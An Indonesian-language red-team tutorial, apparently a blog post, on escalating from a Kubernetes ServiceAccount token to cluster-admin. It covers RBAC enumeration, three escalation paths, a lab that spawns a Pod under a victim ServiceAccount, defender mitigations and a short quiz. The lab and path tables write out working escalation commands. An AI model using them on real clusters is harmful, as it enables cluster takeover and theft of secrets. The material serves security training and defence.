---
title: 'Kubernetes Red Teaming, Bagian 3: Dari Token ServiceAccount ke cluster-admin'
date: '2026-12-10'
tags: ['kubernetes', 'security', 'containers', 'red-team']
summary: 'Token ServiceAccount adalah identitas API di dalam Pod. Petakan izinnya dengan can-i --list atau SelfSubjectRulesReview, lalu pilih jalur naiknya ke cluster-admin, lengkap dengan lab rbac-lab di atas redteam-lab dari Bagian 0.'
authors: ['default']
postLayout: PostLayout
draft: false
series: 'Kubernetes Red Teaming'
seriesPart: 3
---

Dua bagian sebelumnya bergerak ke bawah: menembus batas kernel sampai ke
worker node. Bagian ini berbalik ke atas dari cluster `redteam-lab` (Bagian 0),
memakai context `kind-redteam-lab`, sehingga perintahnya sama di Windows,
Linux, dan macOS. Tidak menyentuh kernel sama sekali, cukup bicara ke API
server memakai token ServiceAccount milik Pod, lalu naik sampai
`cluster-admin`.

## Token itu identitas API, bukan file biasa

File `/var/run/secrets/kubernetes.io/serviceaccount/token` adalah kredensial
*projected* yang mengautentikasi Pod ke API server. Haknya ditentukan oleh
triplet **(verb, resource, scope)**: `get secrets` di satu namespace tidak
sama dengan `get secrets` di seluruh cluster. Pertanyaan pertama untuk
setiap foothold karena itu bukan soal `privileged` atau tidak, melainkan
*token ini bisa apa?* Pertanyaan itu menyentuh persis pelanggaran
[OWASP K02 (Overly Permissive Authorization)](https://kubernetes-top10.owasp.org/).

## Dua jenis token yang perlu dibedakan

Token yang ter-mount ke Pod modern adalah *projected token*: berumur pendek
(umumnya sekitar satu jam) dan dirotasi kubelet sebelum habis. Identitas
pemiliknya tertulis di dalam JWT itu sendiri: claim
`kubernetes.io.serviceaccount` memuat namespace dan nama ServiceAccount,
sehingga nama SA bisa dibaca dari file token tanpa menembak API sama sekali.

Jenis kedua adalah token legacy: Secret bertipe
`kubernetes.io/service-account-token` yang dulu dibuat otomatis untuk
setiap ServiceAccount. Sejak Kubernetes 1.24 secret itu tidak lagi dibuat
otomatis; yang tersisa hanya yang dibuat manual. Token legacy tidak punya
masa berlaku bawaan, dan justru karena itu berbahaya. Satu kali bocor,
berlaku terus sampai secret-nya dihapus.

Perbedaan ini menentukan nilai jalur `get/list secrets`: di cluster modern,
isi Secrets bukan token Pod yang sedang berjalan, melainkan paling banter
token legacy dan kredensial aplikasi lain.

## Enumerasi: pakai kubectl, atau langsung tembak API

Kalau binary `kubectl` tersedia di Pod (misalnya image `netshoot`):

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
kubectl auth whoami
kubectl auth can-i --list -n "$NS"
kubectl auth can-i create pods -n "$NS"          # jalur C
kubectl auth can-i create clusterrolebindings    # jalur B
kubectl auth can-i '*' '*' -n "$NS"              # jalur A (per-namespace)
```

Di Pod biasa hanya ada `curl` atau `wget`. Data yang sama bisa diambil
langsung dari API lewat `SelfSubjectRulesReview`:

```bash
API="https://${KUBERNETES_SERVICE_HOST}:${KUBERNETES_SERVICE_PORT_HTTPS:-443}"
curl -sk -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d "{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectRulesReview\",\
\"spec\":{\"namespace\":\"$NS\"}}" \
  "$API/apis/authorization.k8s.io/v1/selfsubjectrulesreview" | jq .status.resourceRules
```

Output `resourceRules` adalah daftar mentah `{verbs, resources, apiGroups}`
milik token itu. Bacanya sebagai graf izin, bukan daftar teks lepas.

Membaca satu barisnya begini. Potongan output seperti ini:

```json
{
  "verbs": ["create", "get", "list"],
  "resources": ["pods"],
  "apiGroups": [""]
}
```

Terjemahannya satu kalimat: *token ini boleh create, get, dan list Pod di
core API group*, dalam scope yang diminta ke `SelfSubjectRulesReview` tadi.
Baris lain bisa mempersempit izin itu lewat `resourceNames` (hanya objek
tertentu), atau membuka URL non-resource lewat `nonResourceURLs`. Cara
bacanya semuanya sama: verb × resource × scope, lalu cari kombinasi yang
membuka jalur A, B, atau C di bawah.

## Tiga jalur ke cluster-admin

```mermaid
flowchart TB
  tok["Token ServiceAccount<br/>kubectl auth can-i --list"]
  tok -->|"verbs * dan resources *"| a["Jalur A<br/>sudah setara admin"]
  tok -->|"create binding + bind"| b["Jalur B<br/>bind SA ke cluster-admin"]
  tok -->|"create pods"| c["Jalur C<br/>Pod baru pakai SA korban"]
  a --> adm["cluster-admin<br/>atau ekuivalen scope-nya"]
  b --> adm
  c --> adm
```

| Sinyal di `can-i --list` | Jalur | Aksi |
| --- | --- | --- |
| `verbs: ["*"]` dan `resources: ["*"]` pada ClusterRole | **A. Sudah setara admin.** Tidak ada eskalasi, token itu memang `cluster-admin` (atau ekuivalennya dalam scope itu). | `kubectl auth can-i '*' '*'` → `yes` pada scope cluster |
| `create/update` pada `rolebindings`/`clusterrolebindings`, disertai verb `bind` untuk Role tujuan (dan `escalate` bila mengedit Role itu sendiri) | **B. Tulis binding sendiri.** API server sengaja menolak eskalasi tanpa `bind`/`escalate`; kalau izin itu ada, ikat SA sendiri ke `cluster-admin`. | `kubectl create clusterrolebinding pwn --clusterrole=cluster-admin --serviceaccount=$NS:$SA_NAME` |
| `create pods` di namespace yang memiliki SA lebih privileged | **C. Lahirkan Pod sebagai korban.** Pod baru dengan `serviceAccountName` korban otomatis menerima token korban. Pod itu juga bisa `privileged`/`hostPath` ala Bagian 2, kalau Pod Security Admission mengizinkan. | `kubectl run pwn --serviceAccount=<korban> --image=busybox -- sleep 3600`, lalu baca tokennya |

## Tiga jebakan: izin yang terlihat cukup, ternyata tidak

- **Bisa create Pod, tapi SA korban ada di namespace lain.**
  `serviceAccountName` selalu menyelesaikan nama di namespace milik Pod.
  `create pods` di satu namespace tidak bisa meminjam SA dari namespace
  tetangga, jalur C butuh korban yang serumah.
- **Bisa menulis binding, tapi tanpa verb `bind`.** Membuat
  ClusterRoleBinding ke `cluster-admin` adalah eskalasi itu sendiri; API
  server menolaknya kalau pemohon tidak punya `bind` pada Role tujuan.
  Periksa keduanya sebelum merayakan.
- **Bisa create Pod, tapi Pod privileged-nya ditolak.** Di namespace dengan
  Pod Security `restricted`, jalur C tetap jalan, yang ditolak hanya flag
  privileged-nya. Token korban tidak butuh flag itu untuk ter-mount.


## Lab rbac-lab (±10 menit)

Jalankan di cluster `redteam-lab` dari Bagian 0, dengan context
`kind-redteam-lab` aktif. Setupnya sama di Windows, Linux, dan macOS, jadi
perintah di bawah tidak perlu diubah per platform. Siapkan namespace berisi SA
korban yang terikat `cluster-admin` dan SA lemah yang hanya boleh membuat Pod
di namespace itu. Semua binding `cluster-admin` di sini **khusus lab**:

```bash
cat <<'EOF' | kubectl apply -f -
apiVersion: v1
kind: Namespace
metadata: {name: rbac-lab}
---
apiVersion: v1
kind: ServiceAccount
metadata: {name: victim-admin, namespace: rbac-lab}
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata: {name: rbac-lab-victim-admin}
roleRef: {apiGroup: rbac.authorization.k8s.io, kind: ClusterRole, name: cluster-admin}
subjects: [{kind: ServiceAccount, name: victim-admin, namespace: rbac-lab}]
---
apiVersion: v1
kind: ServiceAccount
metadata: {name: weak, namespace: rbac-lab}
---
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata: {name: weak, namespace: rbac-lab}
rules:
- apiGroups: [""]
  resources: ["pods"]
  verbs: ["create", "get", "list"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata: {name: weak, namespace: rbac-lab}
roleRef: {apiGroup: rbac.authorization.k8s.io, kind: Role, name: weak}
subjects: [{kind: ServiceAccount, name: weak, namespace: rbac-lab}]
---
apiVersion: v1
kind: Pod
metadata: {name: attacker, namespace: rbac-lab}
spec:
  serviceAccountName: weak
  containers:
  - name: attacker
    image: busybox:1.36
    command: ["sleep", "3600"]
EOF
```

Serangan di bawah dijalankan dari shell operator memakai token curian. Di
lapangan, langkah yang sama dilakukan dari dalam Pod foothold lewat
`curl` ke `POST /api/v1/namespaces/$NS/pods`:

1. Ambil token penyerang:
   `TOKEN=$(kubectl -n rbac-lab exec attacker -- cat /var/run/secrets/kubernetes.io/serviceaccount/token)`
2. Enumerasi sebagai token itu:
   `kubectl --token="$TOKEN" -n rbac-lab auth can-i --list`, temukan
   `create pods`, tidak ada `*`.
3. Lahirkan Pod sebagai korban:
   `kubectl --token="$TOKEN" -n rbac-lab run pwn --image=busybox:1.36 --serviceAccount=victim-admin -- sleep 3600`
4. Bukti: `kubectl -n rbac-lab get pod pwn -o jsonpath='{.spec.serviceAccountName}'`
   → `victim-admin`. Token di Pod `pwn` kini setara `cluster-admin`.
5. Bersihkan: `kubectl delete namespace rbac-lab`.

Gagal dengan `403`? Periksa scope (Role namespace vs ClusterRole), nama SA,
dan apakah token yang dipakai benar token `weak`. Di cluster dengan Pod
Security Standards `restricted`, Pod privileged pada jalur C ditolak
admission, token korban tetap bisa dipakai tanpa flag privileged.

## Setelah cluster-admin: dampaknya

`cluster-admin` bukan sekadar label tertinggi, ia membuka beberapa hal
sekaligus:

- membaca Secrets di semua namespace, termasuk kredensial aplikasi apa pun
  yang disimpan di situ;
- membuat Pod privileged di namespace mana pun, lengkap dengan token
  ServiceAccount apa pun yang dipilih;
- mengubah RBAC itu sendiri, sehingga eskalasi yang tadinya temporer
  menjadi permanen dan bisa dibagikan.

Itulah kenapa satu ServiceAccount workload yang terikat `cluster-admin`
bukan sekadar salah konfigurasi kecil. Dalam laporan, inilah titik di mana
dampak berhenti menjadi "satu Pod" dan menjadi "seluruh cluster".

## Sisi defender

Pencegahannya tiga lapis. Pertama, least privilege sungguhan: workload
hanya mendapat Role di namespace-nya sendiri, dan Pod yang tidak perlu
bicara ke API server memakai `automountServiceAccountToken: false`.
Tanpa token, jalur ke atas tidak ada. Kedua, review berkala: jalankan
enumerasi artikel ini untuk setiap ServiceAccount workload secara rutin,
dan alert pada binding ke `cluster-admin` yang muncul di luar pipeline.
Ketiga, audit log API server untuk pembuatan `rolebindings` dan
`clusterrolebindings` oleh identitas non-admin, jalur B meninggalkan
jejak persis di sana.

## Uji pemahaman

<details>
<summary>Foothold baru didapat. Langkah pertama yang benar: ambil semua Secrets cluster, daftar permission SA ini, atau buat Pod privileged baru?</summary>

**Jawaban: daftar permission SA ini.** Enumerasi dulu (`can-i --list` /
`SelfSubjectRulesReview`): tanpa peta izin, jalur B/C hanya tebakan dan
`403` membuang waktu.

</details>

<details>
<summary>SA punya <code>create clusterrolebindings</code> plus verb <code>bind</code>. Jalur tercepat: mount hostPath lalu nsenter, baca token di Secrets, atau bind diri ke cluster-admin?</summary>

**Jawaban: bind diri ke cluster-admin.** Jalur B: tulis ClusterRoleBinding
yang mengikat SA itu ke ClusterRole `cluster-admin`. Tanpa verb `bind`, API
server menolak, itulah gerbang anti-eskalasinya.

</details>

<details>
<summary>Hanya punya <code>create pods</code> di namespace berisi SA <code>victim-admin</code>. Gerakan berikutnya: baca Secrets lalu dekripsi manual, jalankan Pod pakai SA korban, atau mount socket containerd lalu escape?</summary>

**Jawaban: jalankan Pod pakai SA korban.** Jalur C: Pod baru dengan
`serviceAccountName: victim-admin` otomatis menerima token korban saat start.
Ini eskalasi tanpa menyentuh RBAC sama sekali.

</details>

> [!NOTE]
> Sumber utama: dokumentasi resmi
> [Kubernetes RBAC Authorization](https://kubernetes.io/docs/reference/access-authn-authz/rbac/)
> (termasuk pencegahan eskalasi via verb `bind`/`escalate` dan ClusterRole
> bawaan `cluster-admin`), dilengkapi referensi
> [`kubectl auth can-i`](https://kubernetes.io/docs/reference/generated/kubectl/kubectl-commands#auth).
> Setelah jalur manual jelas, otomatisasinya dipelajari di
> [Peirates](https://github.com/inguardians/peirates).

Bagian berikutnya turun lagi ke node, tanpa `privileged`: volume `hostPath`
dan socket runtime sebagai dua pintu escape yang tersisa.
